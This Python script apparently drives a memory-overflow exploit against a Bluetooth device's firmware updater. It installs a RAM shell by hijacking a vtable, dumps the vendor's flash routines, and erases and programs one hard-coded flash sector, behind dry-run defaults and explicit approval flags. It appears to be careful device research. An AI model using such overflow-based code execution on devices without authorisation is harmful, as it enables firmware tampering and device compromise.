#!/usr/bin/env python3
"""G1: first controlled flash write, one hard-coded sector of slot A.

Two stages, each with its own shell and its own approval flag:

    audit  (read-only)  ram dump of the stock QSPI retained routines, plus a
                        stock-read-wrapper check.  Needs --i-understand-ram-write.
    write  (flash write) erase 0x002FE000, verify FF, program 16 bytes,
                        verify, erase again, verify FF.  Needs
                        --i-understand-flash-write *and* the audit output.

The write shell accepts only 0x002FE000; every read-back is compared in the
host.  The stock updater wrappers 0xd1a22 / 0xd19f0 do the actual erase and
program, so the vendor's own manual-mode code runs, not a re-implementation.

Usage:
    python3 g1_write.py --stage audit --execute --i-understand-ram-write --no-auth
    python3 g1_write.py --stage write --execute --i-understand-flash-write --no-auth

SPDX-License-Identifier: MIT
"""
from __future__ import annotations

import argparse
import asyncio
import hashlib
import json
import pathlib
import struct
import sys

import live_dump as ld

HERE = pathlib.Path(__file__).parent
REF = pathlib.Path("/tmp/opencode")
TARGET = 0x002FE000
PATTERN = bytes([0x47, 0x31, 0xA5, 0x5A, 0xC3, 0x3C, 0x99, 0x66,
                 0x0F, 0xF0, 0x12, 0xED, 0x7E, 0xE7, 0x81, 0x18])
VT_OFF = 0x280                  # shells are > 0x200 bytes
U32 = struct.Struct("<I")
RAM_LO, RAM_HI = 0x20000800, 0x20001400


class Report:
    def __init__(self):
        self.rows = []

    def check(self, what, ok, detail=""):
        self.rows.append({"what": what, "ok": bool(ok), "detail": detail})
        print(f"  {'PASS' if ok else 'FAIL'}: {what}"
              + (f"  [{detail}]" if detail else ""), flush=True)
        return ok

    @property
    def failures(self):
        return [r for r in self.rows if not r["ok"]]

    def save(self, name):
        (HERE / f"{name}.json").write_text(
            json.dumps(self.rows, indent=2, ensure_ascii=False))
        lines = [f"# {name}", ""]
        for r in self.rows:
            lines.append(f"- {'PASS' if r['ok'] else 'FAIL'}: {r['what']}"
                         + (f" — {r['detail']}" if r["detail"] else ""))
        lines += ["", f"Result: {'FAIL' if self.failures else 'PASS'} "
                      f"({len(self.failures)} problem(s))"]
        (HERE / f"{name}.md").write_text("\n".join(lines) + "\n")


async def install(client, shell: bytes, mtu: int, wait: float, rep: Report):
    span = ld.build_span(shell, VT_OFF)
    payload = ld.cmd32_payload(ld.COUNT, span)
    print(f"install: shell={len(shell)} span={len(span)}", flush=True)
    if not await ld.one_shot(client, payload, 0, 0x21, mtu):
        rep.check("overflow link survived", False)
        return False
    await asyncio.sleep(wait)
    got = ld.messages(list(client.frames))
    if not any(body[:2] == b"\x08\x01" for _t, body in got):
        rep.check("overflow returned 08 01", False)
        return False
    data = await ld.read_chunk(client, 0, 16, mtu, 6.0, 2)
    rep.check("install probe read", data is not None)
    return data is not None


async def restore(client, mtu: int, rep: Report):
    await ld.one_shot(client, b"M6S" + bytes(6), 0, 0x71, mtu)
    await asyncio.sleep(0.8)
    client.frames.clear()
    ok = False
    for value in dict.fromkeys((0, 0x71)):
        client.frames.clear()
        await ld.one_shot(client, b"\x01", value, 0x72, mtu)
        await asyncio.sleep(0.8)
        bodies = [b for _t, b in ld.messages(list(client.frames))]
        if any(b[:2] == b"\x02\x01" for b in bodies):
            ok = True
            break
    rep.check("real gate restored (02 01)", ok)
    return ok


async def command(client, payload: bytes, magic: bytes, mtu: int,
                  timeout: float):
    client.frames.clear()
    if not await ld.one_shot(client, payload, 0, 0x61, mtu):
        return None
    return await ld.wait_for_body(
        client, lambda _t, b: b[:len(magic)] == magic, timeout)


async def read_flash(client, addr, length, mtu, rep, timeout=6.0):
    data = b""
    while len(data) < length:
        n = min(1016, length - len(data))
        chunk = await ld.read_chunk(client, addr + len(data), n, mtu,
                                    timeout, 3)
        if chunk is None or len(chunk) != n:
            rep.check(f"read {addr + len(data):#x}+{n}", False)
            return None
        data += chunk
    return data


async def read_ram(client, addr, length, mtu, rep):
    data = b""
    while len(data) < length:
        n = min(256, length - len(data))
        body = await command(client, b"M6A" + struct.pack("<IH",
                                                          addr + len(data), n),
                             b"M6A1", mtu, 6.0)
        if body is None or len(body) != 8 + n:
            rep.check(f"RAM read {addr + len(data):#x}+{n}", False)
            return None
        data += body[8:]
    return data


async def stage_audit(client, mtu, args, rep: Report):
    shell = (HERE / "audit_shell.bin").read_bytes()
    if not await install(client, shell, mtu, args.wait, rep):
        return

    print("\nsector 0x2fe000 before anything (alias read)", flush=True)
    pre = await read_flash(client, TARGET, 256, mtu, rep)
    if pre is not None:
        rep.check("sector pre-read", True, hashlib.sha256(pre).hexdigest()[:16])

    print("\nstock-read wrapper vs alias read", flush=True)
    body = await command(client, b"M6R" + struct.pack("<IH", TARGET, 16),
                         b"M6R1", mtu, 6.0)
    if body is None:
        rep.check("stock read wrapper replied", False)
    else:
        rep.check("stock read wrapper replied", True)
        rep.check("wrapper == alias read", body[8:] == pre[:16] if pre else False)

    print("\nRAM dump of the stock retained QSPI code", flush=True)
    ram = await read_ram(client, RAM_LO, RAM_HI - RAM_LO, mtu, rep)
    if ram is not None:
        (HERE / "g1-ram.bin").write_bytes(ram)
        rep.check("RAM dump complete", True,
                  f"{len(ram)} bytes, sha256="
                  f"{hashlib.sha256(ram).hexdigest()[:16]}")
        for name, addr in (("0x200009d5", 0x200009D5),
                           ("0x20001155", 0x20001155),
                           ("0x20001181", 0x20001181),
                           ("0x20001205", 0x20001205)):
            off = addr - RAM_LO
            word = struct.unpack("<I", ram[off:off + 4])[0]
            rep.check(f"{name} looks like code", word != 0 and word != 0xFFFFFFFF,
                      f"{word:#010x}")


async def stage_write(client, mtu, args, rep: Report):
    if not (HERE / "g1-ram.bin").exists():
        print("refusing: run the audit stage first (g1-ram.bin missing)")
        rep.check("audit output present", False)
        return
    shell = (HERE / "write_shell.bin").read_bytes()
    if not await install(client, shell, mtu, args.wait, rep):
        return

    print("\n1. pre-read the target sector", flush=True)
    pre = await read_flash(client, TARGET, 0x1000, mtu, rep)
    if pre is None:
        return
    print(f"   pre sha256={hashlib.sha256(pre).hexdigest()}", flush=True)
    rep.check("pre-read 4096 bytes", True)

    print("\n2. erase the target sector", flush=True)
    body = await command(client, b"M6E" + struct.pack("<I", TARGET),
                         b"M6E1", mtu, 8.0)
    if body is None:
        rep.check("erase reply", False)
        return
    status = U32.unpack_from(body, 4)[0]
    rep.check("erase reply", True, f"status={status:#x}")
    after_erase = await read_flash(client, TARGET, 0x1000, mtu, rep)
    if after_erase is None:
        return
    rep.check("sector is FF after erase", after_erase == b"\xff" * 0x1000,
              hashlib.sha256(after_erase).hexdigest()[:16])
    if after_erase != b"\xff" * 0x1000:
        print("ABORT: erase did not produce FF; not programming", flush=True)
        return

    print("\n3. program 16 bytes, one byte per request", flush=True)
    statuses = []
    prog_ok = True
    for i, byte in enumerate(PATTERN):
        body = await command(client,
                             b"M6P" + struct.pack("<I", TARGET + i)
                             + bytes([byte]),
                             b"M6P1", mtu, 8.0)
        if body is None:
            rep.check(f"program byte {i}", False)
            prog_ok = False
            break
        statuses.append(U32.unpack_from(body, 4)[0])
    rep.check("all 16 program replies", prog_ok,
              " ".join(f"{s:#x}" for s in statuses[:4]))
    page = await read_flash(client, TARGET, 256, mtu, rep)
    if page is not None:
        rep.check("programmed bytes match", page[:len(PATTERN)] == PATTERN,
                  page[:len(PATTERN)].hex())
        rep.check("rest of the page still FF",
                  page[len(PATTERN):] == b"\xff" * (256 - len(PATTERN)))

    print("\n4. erase again and verify FF", flush=True)
    body = await command(client, b"M6E" + struct.pack("<I", TARGET),
                         b"M6E1", mtu, 8.0)
    if body is None:
        rep.check("second erase reply", False)
        return
    rep.check("second erase reply", True,
              f"status={U32.unpack_from(body, 4)[0]:#x}")
    final = await read_flash(client, TARGET, 0x1000, mtu, rep)
    if final is not None:
        rep.check("sector back to FF", final == b"\xff" * 0x1000,
                  hashlib.sha256(final).hexdigest()[:16])
        (HERE / "g1-sector-pre.bin").write_bytes(pre)
        (HERE / "g1-sector-post.bin").write_bytes(final)


async def run(args, rep: Report):
    key = bytes.fromhex(ld.KEY_FILE.read_text().strip().removeprefix("0x"))
    client = ld.DfuClient(ld.ADDR, key, mtu=args.mtu, timeout=30.0,
                          auth_mode="new", bluez_path=ld.PATH)
    print(f"connect {ld.ADDR}", flush=True)
    await client.connect()
    mtu = client.mtu
    print(f"mtu in use: {mtu}", flush=True)
    installed = False
    restored = False
    try:
        if args.no_auth:
            print("skip auth (persisted 0x0032 token)", flush=True)
        else:
            await client.authenticate()
            print("auth OK", flush=True)
        client.frames.clear()
        installed = True
        if args.stage == "audit":
            await stage_audit(client, mtu, args, rep)
        else:
            await stage_write(client, mtu, args, rep)
    finally:
        if installed and not restored:
            restored = await restore(client, mtu, rep)
        await client.disconnect()
        print("disconnected", flush=True)
        rep.save(f"g1-{args.stage}-report")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--stage", choices=("audit", "write"), required=True)
    ap.add_argument("--execute", action="store_true")
    ap.add_argument("--i-understand-ram-write", action="store_true")
    ap.add_argument("--i-understand-flash-write", action="store_true")
    ap.add_argument("--no-auth", action="store_true")
    ap.add_argument("--mtu", type=int, default=23)
    ap.add_argument("--wait", type=float, default=0.9)
    args = ap.parse_args()

    shell = "audit_shell.bin" if args.stage == "audit" else "write_shell.bin"
    if not (HERE / shell).exists():
        print(f"missing {shell}; run build_shells.sh")
        return 2
    if not args.execute:
        print(f"DRY RUN — G1 {args.stage} (nothing is sent)")
        if args.stage == "audit":
            print("  1. install audit_shell (RAM overflow only)")
            print("  2. read sector 0x2fe000, compare alias vs stock wrapper")
            print("  3. dump RAM 0x20000800..0x20001400 (retained QSPI code)")
            print("  4. restore the real vtable")
            print("Flags: --execute --i-understand-ram-write")
        else:
            print(f"  1. install write_shell; target is hard-coded {TARGET:#x}")
            print("  2. erase -> verify FF -> program 16 bytes -> verify")
            print("  3. erase again -> verify FF")
            print("  4. restore the real vtable")
            print("Flags: --execute --i-understand-flash-write")
        return 0
    if args.stage == "audit" and not args.i_understand_ram_write:
        print("refusing audit without --i-understand-ram-write")
        return 2
    if args.stage == "write":
        if not args.i_understand_flash_write:
            print("refusing flash write without --i-understand-flash-write")
            return 2
        if not args.i_understand_ram_write:
            print("refusing flash write without --i-understand-ram-write")
            return 2
    rep = Report()
    asyncio.run(run(args, rep))
    print(f"\n{'FAIL' if rep.failures else 'PASS'}: "
          f"{len(rep.failures)} problem(s)")
    return 1 if rep.failures else 0


if __name__ == "__main__":
    raise SystemExit(main())
